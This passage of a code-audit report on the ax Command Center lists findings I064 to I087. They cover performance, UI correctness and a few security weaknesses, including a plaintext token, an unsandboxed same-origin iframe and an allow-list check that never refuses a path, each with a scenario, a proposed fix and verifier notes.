- **Fix:** Resolve a stem with a query on title (plus the disambiguation suffix) instead of loading everything, build an id-to-row HashMap once per listing, fetch rule/skill docs with their updated_at in one list query, and keep one shared read pool for global.db with a `leader(kind, name)` query.
- **Verifier:** fs.rs:377-390: memory_for_stem calls memories(), which is ax_memory::list(pool, 100_000, 0), recomputes every stem and does a linear find. It runs for each per-file lookup. area_pages (fs.rs:513-588) does rows.iter().find per stem, which is quadratic, and for rules and skills it calls saved_page per stem, one query each. The exact count of updated_at queries and the internals of global_policy::leader were not traced (that module is not at the path cited), but the main N x N full-load pattern holds.

#### I064. WebDAV metadata and listings load full file contents

`crates/ax-web/src/dav/fs.rs:1177` · important · performance · effort M · **CONFIRMED**

- **Problem:** DavFileSystem::metadata calls self.lookup, which for a vault folder calls folders::lookup (folders.rs:76) and reads the entire file from disk just to report its length; there is no size cap, so a GET also buffers any file fully in memory. For stored files, stored_below (line 221) selects the `content` blob of every row under a directory only to derive child names and lengths, and the root listing selects every stored blob in the vault.
- **Scenario:** Obsidian or Finder opens the mounted vault with a folder holding a few hundred attachments and videos. Each PROPFIND stats every file, and each stat reads the whole file: listing a folder with 2 GB of media reads 2 GB per refresh; a single 4 GB file can exhaust memory. Listing `/ax/` loads up to 5 MB per stored attachment.
- **Fix:** Add a metadata-only path: std::fs::metadata for folder files, and `SELECT path, is_dir, length(content), updated_at` for dav_files. Stream folder files (or refuse above a limit) instead of reading them into a Vec.
- **Verifier:** fs.rs:1176-1181: metadata calls self.lookup. For folder targets that reaches folders::lookup (folders.rs:69-78), which runs std::fs::read on the whole file only to build Found::File(bytes, ..) for the length. stored_below (fs.rs:221-239) selects the content blob of every row under a prefix, and of every non-draft row for the root, to derive child names. Every stat therefore costs a full read, and GET buffers the whole file in memory.

#### I065. Quality audit is never cached for projects without verbose logs and runs every few seconds

`crates/ax-web/src/mcp_quality.rs:87` · important · performance · effort S · **CONFIRMED**

- **Problem:** The cache hit requires `mtime > 0`. When the project has no verbose log files the mtime is 0, so refresh_snapshot always falls through to audit_project with persist: true. The background watcher calls it every 5 s, each open /mcp-quality/events stream every 3 s, and concurrent callers are not coalesced. The watcher is also spawned inside router(), so it starts for every router construction, tests included, and never stops.
- **Scenario:** A project where verbose MCP logging is off (the default) is open in Command Center: a full audit scans transcripts on a blocking thread and rewrites the snapshot file every 3-5 seconds for as long as the server runs, visible as steady CPU and disk writes on an idle machine.
- **Fix:** Cache on (root, mtime) regardless of mtime being 0 and add a minimum interval; guard the refresh with a mutex so only one audit runs at a time; start the watcher from serve_with (or lazily on first request) with a shutdown handle.
- **Verifier:** mcp_quality.rs:77-116: the cache hit requires `mtime > 0`. With no verbose log files, latest_verbose_log_mtime_ms returns 0, so every call runs audit_project with persist: true on spawn_blocking. audit_project (ax-usage mcp_audit.rs:1418+) reads the merged log and loads transcript events on every run. spawn_watcher (line 167) ticks every 5 s and is started inside router() (line 49) with no stop. Each SSE stream calls refresh every 3 s (line 260), and concurrent calls are not coalesced.

#### I066. A new global database pool is opened and its schema initialized on almost every request

`crates/ax-web/src/policy.rs:735` · important · performance · effort M · **CONFIRMED**

- **Problem:** ax_global_db::open_and_init creates a fresh SqlitePool and runs initialize_schema each time (ax-global-db/src/lib.rs:46). It is called per request from open_global_pool (735), relocate_policy (794), delete_policy_copy (977), annotate_policy_list (1760, on every rules and skills list), share_auth.rs:30 (every client-token request), skill_catalog_api.rs:176, specs.rs:202, and through access_api::pool() in the publications authorize middleware (remote_mcp_publications.rs:87) and replication status (replication_setup.rs:535). None of the pools are closed explicitly.
- **Scenario:** The Policy page lists rules and skills and polls status: each call opens new connections to ~/.ax/global.db, replays the schema statements and drops the pool. Under an agent using client tokens this happens on every HTTP call and competes for the SQLite write lock with the CLI and MCP processes.
- **Fix:** Keep one lazily initialized global pool in WebHub (or a tokio OnceCell) and hand out clones; run schema initialization once at startup.
- **Verifier:** open_and_init (ax-global-db/src/lib.rs:46-50) opens a new SqlitePool with max_connections 3 and runs initialize_schema every time it is called. It is called per request from policy.rs:736/794/977/1760 (annotate_policy_list on every rules or skills list), share_auth.rs:30 (every request with an axc_/axn_ bearer token), skill_catalog_api.rs:176 and access_api::pool() (165). specs.rs:202 goes through open_global_pool. None of these handlers close their pool explicitly; each pool is just dropped. The cost and the extra lock contention follow from that code.

#### I067. Path rewrite copies the rest of the document for every candidate, on the async runtime

`crates/ax-web/src/sonar_proxy.rs:742` · important · performance · effort M · **CONFIRMED**

- **Problem:** slash_starts_route_path does `let rest: String = chars[slash_i + 1..].iter().collect();` only to test a short prefix. rewrite_quoted_root_paths calls it for every `"/x`, `'/x`, `("/x` and `url(/x`, so the cost is O(n × matches). The text is also expanded to a Vec<char> first (4 bytes per char) and the whole pass runs inline in the handler, with no caching, on every proxied JS/CSS/JSON/HTML response.
- **Scenario:** A 2 MB minified SonarQube bundle with about a thousand quoted root paths copies on the order of gigabytes of chars per request. The request takes seconds and the tokio worker is blocked for that time, so other Command Center requests stall while the Sonar UI loads its chunks.
- **Fix:** Compare against the prefixes directly on the slice (or work on bytes with str::starts_with on the remaining &str). Move the rewrite into spawn_blocking and cache rewritten static assets by upstream path and ETag.
- **Verifier:** slash_starts_route_path (sonar_proxy.rs:741) does `chars[slash_i + 1..].iter().collect::<String>()` for every candidate whose next char is a letter, only to test prefixes. rewrite_quoted_root_paths builds a Vec<char> of the whole text and calls it per quote or paren candidate. rewrite_proxy_text runs this twice (lines 669 and 671), inline in the async handler, with no spawn_blocking and no cache, for every JS/CSS/JSON/HTML/XML response. The cost is O(n x matches). The exact figure in the scenario (gigabytes) is an estimate, but the order of magnitude is plausible.

#### I068. Every HTTP request opens a new global.db pool and runs schema initialisation

`crates/ax-web/src/web_auth.rs:1316` · important · performance · effort M · **CONFIRMED** (also reported in security)

- **Problem:** db() (line 104) calls ax_global_db::open_and_init, which builds a fresh SqlitePool (up to 3 connections) and runs initialize_schema each time. gate() calls db() and the `enabled` query before it checks whether the path is even gated, so static SPA assets pay for it too, and each web-auth handler opens a second pool. Pools are never closed explicitly. A transient open failure (busy schema init, file lock) also turns every request, including the SPA shell, into a 500.
- **Scenario:** Loading the Command Center fetches dozens of assets and API calls; each one opens SQLite, applies pragmas, runs the schema check, then drops the pool. Under a burst (graph page plus SSE reconnects) this multiplies file-descriptor churn and latency, and competes for the write lock with the session `UPDATE`.
- **Fix:** Open the global pool once at startup (store it in WebHub or a OnceCell) and pass it to the gate and handlers. Move the `excluded`/non-API early return above any database work.
- **Verifier:** db() (lines 104-110) calls open_and_init, which builds a new SqlitePool with max_connections(3) and runs initialize_schema on every call (ax-global-db/src/lib.rs:28-50). Nothing caches it. gate() calls db() and enabled() first (lines 1316-1323), before the excluded/static-path early return at line 1327, so static assets pay the cost too, and any open failure turns those requests into a 500. Each handler opens another pool. The impact is performance and resilience, not correctness.

#### I069. Authentication has no HTTP-level tests; one test checks SQL written inside the test

`crates/ax-web/src/web_auth.rs:1483` · important · tests · effort M · **CONFIRMED**

- **Problem:** The tests in this file cover a few pure helpers. No test drives password_login, setup, configure, recover_login, user_password, the rate limiter, session expiry, or the gate's role and Origin checks through the router (command_center_hardening.rs only checks an unauthenticated 401 and the share token). `recovery_verifiers_are_consumed_once` executes its own UPDATE statement rather than recover_login, so it proves nothing about production code, and `local_owner_can_set_a_password_without_a_web_session` tests `a && b`.
- **Scenario:** The self-comparing Origin check, the missing /api/agent role rule and the proxied-owner path (see other findings) all pass the current suite; a regression in login or recovery would not be detected.
- **Fix:** Add router tests using `oneshot` with a ConnectInfo extension: enable login, sign in, then assert 401/403/200 for each role on representative paths, foreign Origin rejection, lockout after 5 failures, recovery-code single use through the endpoint, and refusal of session-less management from a proxied Host.
- **Verifier:** recovery_verifiers_are_consumed_once (1483-1508) runs its own UPDATE statement and never calls recover_login. local_owner_can_set_a_password_without_a_web_session (1526-1530) tests local_owner_can_manage_without_session, which is literally `trusted_local && local` (61-63). The remaining unit tests cover helpers only. tests/command_center_hardening.rs has just two tests, one on vault and share-token access and one on the terminal socket's Origin. None drives password_login, setup, recover_login, the rate limiter or the gate's role checks through the router.

#### I070. is_path_allowed can never refuse a path, because the browse roots include the filesystem root

`crates/ax-web/src/workspace.rs:76` · important · maintainability · effort M · **CONFIRMED**

- **Problem:** allowed_browse_roots starts from default_browse_roots(), which adds `/` on Unix and every drive letter on Windows (ax-agent config.rs:182-199), plus every recent project (which /recent/add accepts without validation). `target.starts_with(root)` is therefore always true, so the "Path is outside allowed browse roots" / "Path not allowed" branches in browse, switch, mkdir, init and purge are dead. The check looks like a sandbox to a reader but is not one, and each call re-reads the global config file and canonicalises about 25 paths synchronously on the async runtime.
- **Scenario:** `POST /api/workspace/mkdir {"parent":"/etc","name":"x"}` or `GET /api/workspace/browse?path=/` passes the check. A maintainer relying on this guard (for example when exposing the hub remotely) gets no protection.
- **Fix:** Decide the intended policy. If any folder may be chosen, delete the check and say so. If a sandbox is wanted, remove `/` and the drive roots from the allow-list, do not treat `recent` entries as roots, reject paths that fail to canonicalise, and compute the roots once per request off the runtime.
- **Verifier:** allowed_browse_roots (workspace.rs:58-74) starts from default_browse_roots(). In ax-agent config.rs:193-199 that pushes "/" on non-Windows, and config.rs:184-191 pushes every existing drive root on Windows. Any canonical target starts_with "/" (or its drive root), so is_path_allowed (76-84) always returns true and the 'Path not allowed' branches in browse, switch, mkdir, init and purge never fire. It also re-reads the config and canonicalizes every root synchronously on each call.


### Command Center UI (pages, components) (31)

#### I071. Share API token is kept in the per-project config and round-trips through the browser

`crates/ax-web/web-ui/src/components/PolicyShareSettingsSection.tsx:526` · important · security · effort M · **CONFIRMED**

- **Problem:** The GitLab/GitHub token is a field of ShareConfig (`config.github.token`), loaded with fetchShareConfig, held in React state and written back with saveShareConfig on blur. The card itself states the config is 'stored in {configPath}' (default ax.json, line 386), a file that normally lives in the repository.
- **Scenario:** A user pastes a personal access token into 'API token (optional)'. It is saved into the project's ax.json in clear text and can be committed and pushed with the project; it is also returned in full to any browser session that can read the share config.
- **Fix:** Store the token outside ax.json (OS keychain or a user-level secrets file with 0600), have the API return only `tokenSet: true` or a masked prefix, and accept a new value write-only. Confirm on the server side that the GET never returns the secret.
- **Verifier:** GithubShareConfig.token (ax-share/src/config.rs:117-123) is serialized into the `share` section of the project-root ax.json by write_share_at, in plain text. GET /share/config returns share_config_for_api, which is load_share_config with no redaction, so the full token is sent to the browser. The input at PolicyShareSettingsSection.tsx:526 saves it on blur. ax init also writes workspace members to ax.json, which makes it a project file. The ax repo gitignores ax.json for itself, but nothing found ignores it in user projects.

#### I072. SonarQube UI is embedded same-origin with no sandbox

`crates/ax-web/web-ui/src/pages/SonarQube.tsx:659` · important · security · effort L · **CONFIRMED**

- **Problem:** The dashboard iframe (and the 'Open in new tab' link) load `/api/ship/sonar/ui/…`, a reverse proxy on the Command Center's own origin, with no `sandbox` attribute. All SonarQube scripts, plugins and any injected content therefore run with the same origin as the ax API.
- **Scenario:** A stored XSS or malicious plugin in the local SonarQube instance (for example through analysed project content rendered in the Sonar UI) can call ax endpoints from the frame: PUT /api/ship/config to change the test runner command, POST /api/lsp/install, policy writes, memory deletes.
- **Fix:** Serve the proxied UI from a separate origin (dedicated port or host) so the browser isolates it, or at minimum sandbox the iframe without `allow-same-origin` and add a restrictive CSP on the proxy responses. The backend proxy should be reviewed together with this page.
- **Verifier:** SonarQube.tsx:659-667 renders <iframe src={dashboardEntry}> with no sandbox attribute; dashboardEntry is under SONAR_UI_PUBLIC_PREFIX '/api/ship/sonar/ui' (sonar_proxy.rs:18), served by the Command Center on its own origin. The proxy also strips SonarQube's own content-security-policy, x-frame-options and COOP/COEP headers (sonar_proxy.rs:646-659), so Sonar's defences are removed too. Any script running in Sonar's UI therefore runs same-origin with the ax API. Exploitation still needs an XSS or a malicious plugin in Sonar, but the missing isolation is real. Note that sandbox plus allow-same-origin would not fix it; a separate origin would.

#### I073. Typed continuity fields are wiped whenever a new log line arrives

`crates/ax-web/web-ui/src/components/ContinuityPanel.tsx:33` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `useEffect(() => setDraft(values), [values])` resets the whole draft when the `values` prop changes identity. pages/Logging.tsx passes `pickedContinuity ?? stats.continuity`, and stats.continuity is rebuilt by computeMcpTraceStats (filledContinuityFieldsFromTrace) on every trace event, so it is a new object for each live line.
- **Scenario:** On the Logging page with a live session, open Context continuity and type a Task or Target agent without first clicking a row. The next MCP log event publishes new stats, `values` changes, and the typed text is replaced by the derived values.
- **Fix:** Only merge incoming values into fields the user has not edited (track a dirty set), or compare values field by field and reset only when the session/turn ids actually change.
- **Verifier:** ContinuityPanel.tsx:32-34 does setDraft(values) whenever values changes identity. Logging.tsx:47 passes pickedContinuity ?? stats.continuity. stats comes from the MCP_TRACE_STATS event, which McpTraceLive publishes (line 563) from a useMemo keyed on entries. computeMcpTraceStats (lib/mcpTraceEvents.ts:115-142) builds a new continuity object with filledContinuityFieldsFromTrace every time. So each new live entry replaces the draft. keep() is only applied in the field setter (line 103), not in this reset. When no row was picked, typed text is wiped.

#### I074. Symbol and source fetches have no cancellation, so a slow response overwrites the current file

`crates/ax-web/web-ui/src/components/FilePreview.tsx:43` · important · correctness · effort S · **CONFIRMED**

- **Problem:** Neither effect (lines 37-53 and 55-60) guards against a stale response. NodeDetail.tsx in the same folder does this correctly with a `cancelled` flag.
- **Scenario:** Click file A (large, slow) and then file B. B's response arrives first and renders; A's response then arrives and replaces the symbol list or source with A's content under B's header.
- **Fix:** Add a `cancelled` flag (or AbortController) to both effects and ignore results after cleanup.
- **Verifier:** FilePreview.tsx:37-60 has no cancelled/alive guard on fetchNodes or fetchSource, and Files.tsx:488 renders <FilePreview file={selected}> without a key, so the component stays mounted when the file changes. A slow response for file A that resolves after B's calls setNodes/setTotal (or setSource) with A's data under B's header. The source effect has the same race: after the reset to null, a fetch for B starts while A's fetch is still pending, and whichever resolves last wins.

#### I075. Filter-mode expansion is written into the persisted browse-mode state

`crates/ax-web/web-ui/src/components/FileTree.tsx:272` · important · correctness · effort S · **CONFIRMED**

- **Problem:** While a filter is active the effect adds every ancestor of every match to `expanded` and saves the result under EXPANDED_KEY, the same key that browse mode restores on mount. The second effect (279-284) then calls onLoadPrefix for every restored path.
- **Scenario:** Type a broad filter such as `a` in Files. Hundreds of folders are marked expanded and persisted. Clear the filter or reload: the tree opens all of them and issues one lazy-load request per folder, on every visit until 'Collapse all' is pressed.
- **Fix:** Keep the filter expansion in separate, non-persisted state and only save paths the user toggled in browse mode.
- **Verifier:** FileTree.tsx:268-274: in filter mode every ancestor of every match (folderPathsToExpand at 82-94) is added to `expanded` and written with saveJson(EXPANDED_KEY). The tree is not remounted when the filter is cleared (Files.tsx:460 has no key), so `expanded` keeps those paths. The effect at 279-284 then runs again, because filterActive is false and onLoadPrefix is now passed, and calls onLoadPrefix for each one. On reload, loadExpandedSet restores the same set and repeats the loads.

#### I076. Escape or a click on another node discards unsaved rule/skill edits without warning

`crates/ax-web/web-ui/src/components/PolicyGraphOverlay.tsx:70` · important · correctness · effort M · **CONFIRMED**

- **Problem:** The window keydown handler closes the selected item on any Escape, including one pressed inside the editor textarea. Selecting another node swaps the workspace via `key={node.key}`. PolicyRuleInlineWorkspace and PolicySkillInlineWorkspace have no dirty tracking; their load effect also does setBody('') when the id prop changes, and Back calls onClose directly.
- **Scenario:** In the policy graph, open a rule, write several paragraphs, then press Escape (for example out of habit after the `[[` picker closed) or click a neighbouring node. The editor unmounts and the text is lost.
- **Fix:** Track a dirty flag in the workspaces (compare with the loaded doc), expose it to the host, and confirm before closing or switching. Ignore Escape in the overlay when the event target is an input, textarea or contenteditable.
- **Verifier:** The window keydown handler in PolicyGraphOverlay.tsx:67-76 calls setSelected(null) on any Escape, which unmounts the workspace. Both workspaces are rendered with key={node.key} (lines 160-170), so selecting another node remounts them. PolicyRuleInlineWorkspace saves only through the explicit Save button (save() at ~94), has no dirty tracking, its load effect calls setBody(''), and Back calls onClose directly. Unsaved body edits are therefore lost with no prompt. Only an Escape that the picker handles itself with stopPropagation would not reach the window listener.

#### I077. Property name input disappears after the first typed character

`crates/ax-web/web-ui/src/components/PolicyPropertiesEditor.tsx:87` · important · correctness · effort S · **CONFIRMED**

- **Problem:** showNameInput is `!row.key.trim() || renaming === index`. A new row has an empty key and renaming is null, so the input shows. The first keystroke makes the key non-empty, showNameInput becomes false and the input is replaced by the label button, so focus is lost mid-word.
- **Scenario:** Click Add property and type `owner`. After `o` the input unmounts and becomes a button labelled `o`; the remaining letters go nowhere. The user has to click the label (which sets renaming) to keep typing.
- **Fix:** Set renaming to the new row's index when a property is added (and keep it until blur), or track an `editingName` flag per row instead of deriving input visibility from the key being empty.
- **Verifier:** PolicyPropertiesEditor.tsx:87 showNameInput = !row.key.trim() || renaming === index. Add property commits a row with key '' and renaming stays null. The first onChange (line 98) calls update(), which sets key to 'o', so on the next render showNameInput is false and the input is replaced by the label button (103-111). Nothing sets renaming on focus or on typing, so focus is lost after one character.

#### I078. Globs and triggers containing a comma are split and saved corrupted

`crates/ax-web/web-ui/src/components/PolicyRuleInlineWorkspace.tsx:104` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The editor keeps globs/triggers/tags as a comma-joined string (lines 75-77: normalized.globs.join(', ')) and turns it back into a list with parseCsv on every render and on save (lines 99-105). A value that itself contains a comma does not survive that round trip. The same pattern is in PolicySkillInlineWorkspace.tsx (triggers/tags, lines 73-74 and 96-104).
- **Scenario:** A rule file has the glob `src/**/*.{ts,tsx}` (a normal brace glob). The user opens the rule, changes only the body and clicks Save. globsText is `src/**/*.{ts,tsx}`, parseCsv returns [`src/**/*.{ts`, `tsx}`], and that broken pair is written back. The rule silently stops matching.
- **Fix:** Hold globs, triggers and tags as string[] state (PolicyChipField already works with arrays) and drop the CSV string state and parseCsv from the load/save path in both workspaces.
- **Verifier:** PolicyRuleInlineWorkspace.tsx:75-77 joins globs/triggers/tags with ', '; parseCsv (line 27-29) splits on every ','. save() (104-105) and the chip fields (282, 285, 290) all re-parse with parseCsv, so a brace glob like `src/**/*.{ts,tsx}` becomes ['src/**/*.{ts','tsx}'] and is written back by savePolicyRule. PolicySkillInlineWorkspace.tsx uses the same parseCsv for triggers/tags (96, 104, 263, 268).

#### I079. Restore diff can show one item's hunks under another item's key

`crates/ax-web/web-ui/src/components/PolicyZipPackageModals.tsx:471` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `openDiff` sets `activeKey` immediately and then awaits `diffPolicyPackageItem` with no check that the item is still the active one when the response arrives. `onSetTake` then writes `decisions[activeKey]` using `diffHunks.length` from whichever response landed last.
- **Scenario:** Click rule A, then quickly rule B. B's diff arrives first, A's second. The pane is titled B but shows A's hunks; ticking 'New' on a hunk stores a per-hunk decision for B computed from A's hunk count, and Restore sends it.
- **Fix:** Capture the key (or a request counter in a ref) before the await and drop the result if it no longer matches `activeKey`. Store hunks keyed by item so decisions are always derived from the matching diff.
- **Verifier:** PolicyZipPackageModals.tsx:471-490: `openDiff` sets `activeKey` before awaiting `diffPolicyPackageItem`. Nothing checks that the key is still active when the response lands, and there is no abort or sequencing. The later response therefore overwrites `diffHunks` while the pane shows `activeKey` from the last click. `onSetTake` (679-686) writes `decisions[activeKey]` using `diffHunks.length` from that stale response, and Restore sends the result. It needs responses to arrive out of order, which is plausible because each diff call sends the zip.

#### I080. Errors from replication setup are never shown inside the open dialog

`crates/ax-web/web-ui/src/components/ReplicationSetup.tsx:184` · important · correctness · effort S · **CONFIRMED**

- **Problem:** Line 184 renders `{error && !setupOpen && ...}` inside the `setupOpen && <ModalShell>` block, so the condition is always false. The only other place the error is rendered is line 132, in the page underneath the modal overlay. The Restart modal (line 212) and the Stop confirmation (line 214) render no error at all.
- **Scenario:** Choose Replica, enter a wrong credential and press 'Connect to Primary'. The request fails, the button returns to its idle label and the dialog shows nothing; the message is on the page behind the overlay.
- **Fix:** Render `error` inside each modal (drop the `!setupOpen` guard) and hide the page-level copy while a modal is open, as RemoteHostSetup does with `error && !open`.
- **Verifier:** Line 184 `{error && !setupOpen && ...}` sits inside the `{setupOpen && <ModalShell>}` block, so it is always false. `activate` -> `action()` (lines 90-96) catches the error with `setError` and resets `phase` to 'idle'. The only other place the error renders is line 132, on the page behind the portal overlay. The Restart modal (line 212) and the Stop modal (line 214) render no `error`. Only the Remove modal (line 213) does.

#### I081. Mount effect refetches agent status in an endless loop

`crates/ax-web/web-ui/src/components/agent/AgentTerminal.tsx:147` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The initial-load effect depends on `labelFor`, which is `useCallback(..., [catalog])`. The effect calls `refreshConfig()`, which always does `setCatalog(<new array from JSON>)`. That gives `labelFor` a new identity, which re-runs the effect, which fetches again. `fetchAgentStatus` has no cache, so nothing stops the cycle. Each pass that reaches the end also calls `pushSystem(...)` when the initial agent is external and the user has not picked one.
- **Scenario:** Open the agent terminal with `last_terminal_agent` set to an external CLI. `/api/agent/status` is requested back-to-back for as long as the panel is mounted, and `lines` gains one 'Interactive X CLI - profile ...' entry per round trip, growing without bound.
- **Fix:** Run the load once: use `[]` deps (or `[refreshConfig]`) and resolve the label from the freshly fetched `data.catalog` inside the effect instead of from `labelFor`. Alternatively keep `labelFor` in a ref.
- **Verifier:** AgentTerminal.tsx:86-91 `refreshConfig` always calls `setCatalog(data.catalog ?? data.targets ?? [])` with a freshly parsed (or new empty) array. `labelFor` (112-118) is `useCallback(..., [catalog])`, so it gets a new identity after every fetch. The mount effect (120-147) lists `labelFor` as a dependency, so it runs again and fetches again, with nothing to stop it. The loop runs for every agent, builtin included. For an external initial agent with `userPickedAgentRef` false, each pass also calls `pushSystem`, so `lines` grows without limit.

#### I082. Hard-coded dark fallbacks behind undefined variables break the light theme

`crates/ax-web/web-ui/src/index.css:15424` · important · correctness · effort S · **CONFIRMED**

- **Problem:** Several rules rely on `var(--undefined, <dark hex>)`, so the dark hex always wins: .policy-context-menu-item:hover/:focus -> `var(--list-hover, #2a2d2e)` (15424), .policy-property-remove -> `var(--panel, #161616)` (3914), .policy-db-legend -> `var(--text-muted, #9d9d9d)` (15382), .image-lightbox-bar -> `var(--vscode-foreground, #ccc)` (9055). The app ships an 'azure-light' theme (lib/themes.ts: bgPanel #ffffff, text #323130) and portal.css does not override these selectors.
- **Scenario:** Light theme, right-click a policy row: the hovered or keyboard-focused menu item gets a #2a2d2e background while its text stays var(--text) = #323130, roughly 1.1:1 contrast, i.e. unreadable. Hovering a policy property row shows a near-black remove chip on a white card.
- **Fix:** Use theme tokens: --bg-hover for the menu hover, --bg-panel for the remove chip, --text-dim for the legend, --text for the lightbox bar.
- **Verifier:** index.css:15422-15425 sets `background: var(--list-hover, #2a2d2e)` and --list-hover is undefined, so #2a2d2e always applies. The item text is var(--text), which azure-light (lib/themes.ts:26-31) sets to #323130. portal.css styles .policy-context-menu (152, 336, 369) but not the item's hover or focus state, so in the light theme the hovered or focused item has dark text on a near-black background. The other cases also hold: 3914 `var(--panel, #161616)`, 15382 `var(--text-muted, #9d9d9d)` and 9055 `var(--vscode-foreground, #ccc)` all use undefined variables, so their dark fallbacks always apply.

#### I083. --panel is never defined: continuity panel, copy button, trace filter bar and 'new' pill get transparent backgrounds

`crates/ax-web/web-ui/src/index.css:16094` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `var(--panel)` is used without fallback at 6182 (.mcp-trace-filters), 6424 (.ax-new-pill), 16094 (.continuity-panel) and 16181 (.continuity-prompt-copy). No stylesheet defines --panel and applyTheme (lib/themes.ts) only sets --bg-panel. The declarations are invalid at computed-value time, so background falls back to transparent. None of these four is overridden in portal.css except .mcp-trace-filters.
- **Scenario:** .continuity-prompt-copy is absolutely positioned over the prompt text (top:18px; right:6px); with a transparent background the prompt text shows through the Copy button. .ax-new-pill floats over the scrolling trace list (z-index 4) and is see-through, so its label overlaps list rows.
- **Fix:** Replace `var(--panel)` with `var(--bg-panel)` in all four rules (and in the fallback chains at 3914 and 5930).
- **Verifier:** --panel is not defined anywhere (grep for `--panel:` finds nothing, and applyTheme in lib/themes.ts:201-236 sets only --bg-panel). It is used with no fallback at 6182, 6424, 16094 and 16181, so those backgrounds compute to transparent. portal.css:248 overrides only .mcp-trace-filters. .continuity-prompt-copy (ContinuityPanel.tsx:193) is absolutely positioned (16170-16183) and has no other background rule, so prompt text shows through it. The claim about .ax-new-pill (NewArrivalPill.tsx:29) holds, but `backdrop-filter: blur(10px)` blurs the rows behind it, so it is frosted rather than fully see-through.

#### I084. Tree refresh reads a stale loaded-prefix ref and skips reloading expanded folders

`crates/ax-web/web-ui/src/pages/Files.tsx:249` · important · correctness · effort S · **CONFIRMED**

- **Problem:** `refreshTree` awaits `loadRoots()`, which replaces `files` with only the root files and resets `loadedPrefixes` to `{''}`, then calls `loadPrefix(prefix)` for each previously loaded folder. `loadPrefix` returns early when `loadedPrefixesRef.current.has(prefix)`, and that ref is only reassigned during render. The state updates made after an await are rendered in a later task, so the ref still holds the old set when the loop runs. (Reasoned from the code; not executed.) The mount effect and the debounce effect also both call `loadRoots`, fetching the roots twice on first load.
- **Scenario:** Expand two repositories in browse mode and press the tree's Refresh button: the root list reloads, the expanded folders' files are dropped from `files`, and every `loadPrefix` call is skipped, so the folders appear empty until collapsed and expanded again.
- **Fix:** Have `refreshTree` fetch roots and all loaded prefixes itself and set `files`/`loadedPrefixes` once (as `liveRefreshTree` already does), or give `loadPrefix` a `force` argument and update the ref synchronously when resetting.
- **Verifier:** refreshTree (240-252) reads prefixes, then `await loadRoots()`, which calls setFiles(rootFiles) and setLoadedPrefixes(new Set([''])) after its own await (97-106). loadedPrefixesRef is only updated during render (83). With React 18.3 (package.json), these updates outside an event handler run as a scheduler task, after the microtask in which refreshTree resumes. So loadPrefix's guard `loadedPrefixesRef.current.has(prefix)` (136) still sees the old set and returns early for every prefix. The expanded folders lose their files and are not reloaded. On mount, the effect at 128 and the debounce effect (226 -> loadBrowseMode -> loadRoots at 213) both call loadRoots, so the roots are fetched twice.

#### I085. 'As of' time travel never returns to the live graph and live updates leak into the snapshot

`crates/ax-web/web-ui/src/pages/Graph.tsx:229` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The as-of effect returns early when `asOfMs` is null, and the main load effect depends only on `[limit, viewMode, system]`, so moving the slider back to 100 sets `asOfMs` to null without reloading. `mergeLive` has no `asOfMs` check, so graph change events merge current nodes into a historical snapshot. The as-of fetch also ignores `system` and domain mode, and every slider step fires a request with no debounce.
- **Scenario:** Drag 'As of' to 30 days ago, then back to the right: the label reads 'now' but the canvas still shows the 30-day-old graph until the density or system changes. While viewing the old snapshot, an index sync fires a `graph` live event and today's nodes are added to the historical view with spark markers.
- **Fix:** Add `asOfMs` to the main effect's dependencies (call `load()` when it becomes null), return early from `mergeLive` when `asOfMs != null`, and debounce or commit the slider on pointer-up.
- **Verifier:** The as-of effect (Graph.tsx:229-270) returns early when asOfMs is null. The slider handler (lines 1485-1487) sets asOfMs to null at 100%, and the main load effect depends only on `[limit, viewMode, system]` (line 687). Nothing reloads the live graph, so the label says 'now' while the old snapshot stays on the canvas. mergeLive (line 497) checks only domain mode and `loading`, not asOfMs, so live 'graph' events merge current nodes into the historical view, with spark markers. fetchGraphAsOf(asOfMs, limit) does not pass `system`. Each onChange step fires a new request with no debounce.

#### I086. Vault is capped at the first 200 memories, but counts, deep links and related chips assume the full set

`crates/ax-web/web-ui/src/pages/Memory.tsx:120` · important · correctness · effort M · **CONFIRMED**

- **Problem:** `fetchMemories({ limit: 200 })` is the only list load and there is no pagination. 'from git', 'manual / agent' and 'cli turns' are counted from those 200 rows and shown beside the true `total`. `selected` is looked up in `shown`, so a `memoryId` route or a related-memory chip pointing outside the loaded/filtered rows opens nothing. The card text calls it 'the full list'.
- **Scenario:** A project with 1,500 memories: the strip shows 'total 1500' but the source counts add up to 200. Opening a link to an older memory, or clicking a related chip for one, silently shows no blade. Inbox filters (stale/foreign/candidates) only ever match ids inside the first 200.
- **Fix:** Add paging or infinite scroll, take the per-source counts from the server, and fetch a single memory by id when the selected id is not in the loaded page.
- **Verifier:** Memory.tsx:120 and :180 are the only list loads (fetchMemories limit 200, no offset/pagination). gitCount/cliTurnCount/manualCount (321-325) are computed from `memories` (max 200) while `total` comes from page.total. `selected` is `shown.find(...)` (308), so a memoryId route (101/153) or a related chip (onSelect -> setSelectedId, 726/983) for an id outside the loaded/filtered rows yields selected=null and no blade. Inbox filter (303) only intersects inboxIds with the loaded pool. Line 545 says 'This is the full list of stored memories'.

#### I087. Row actions resolve by bare id, so a project rule and a global copy with the same id collide

`crates/ax-web/web-ui/src/pages/PolicyRules.tsx:274` · important · correctness · effort M · **CONFIRMED**

- **Problem:** The list can hold several rows with the same id (a project rule plus global.db copies; `rowKey` and `resolveOpenTarget` exist for exactly that), but `ruleById = new Map(visible.map(r => [r.id, r]))` keeps only the last row per id and PolicyCalmList passes only `item.id` to onRowClick/onEdit/onDelete/onToggleEnabled. `remove`, `toggleEnabled` and `toggleItemStorage` also patch state with `r.id === id`. PolicySkills.tsx line 263 (`skillByName`) has the same defect.
- **Scenario:** Project has rule `foo`; global.db holds `foo` from another project. The Map keeps the global row. The user clicks the trash icon on the project row: `ruleById.get('foo')` is the global row, so `deletePolicyCopy('rule','foo',projectId)` deletes the other project's copy. In the opposite order, deleting the global row calls `remove('foo')` and deletes the local rule. Edit and open also pick the wrong origin.
- **Fix:** Key rows by `rowKey` (id + origin + projectId) end to end: have PolicyCalmList pass `item.key` to its callbacks, build the lookup Map on that key, and match state updates on the same key.
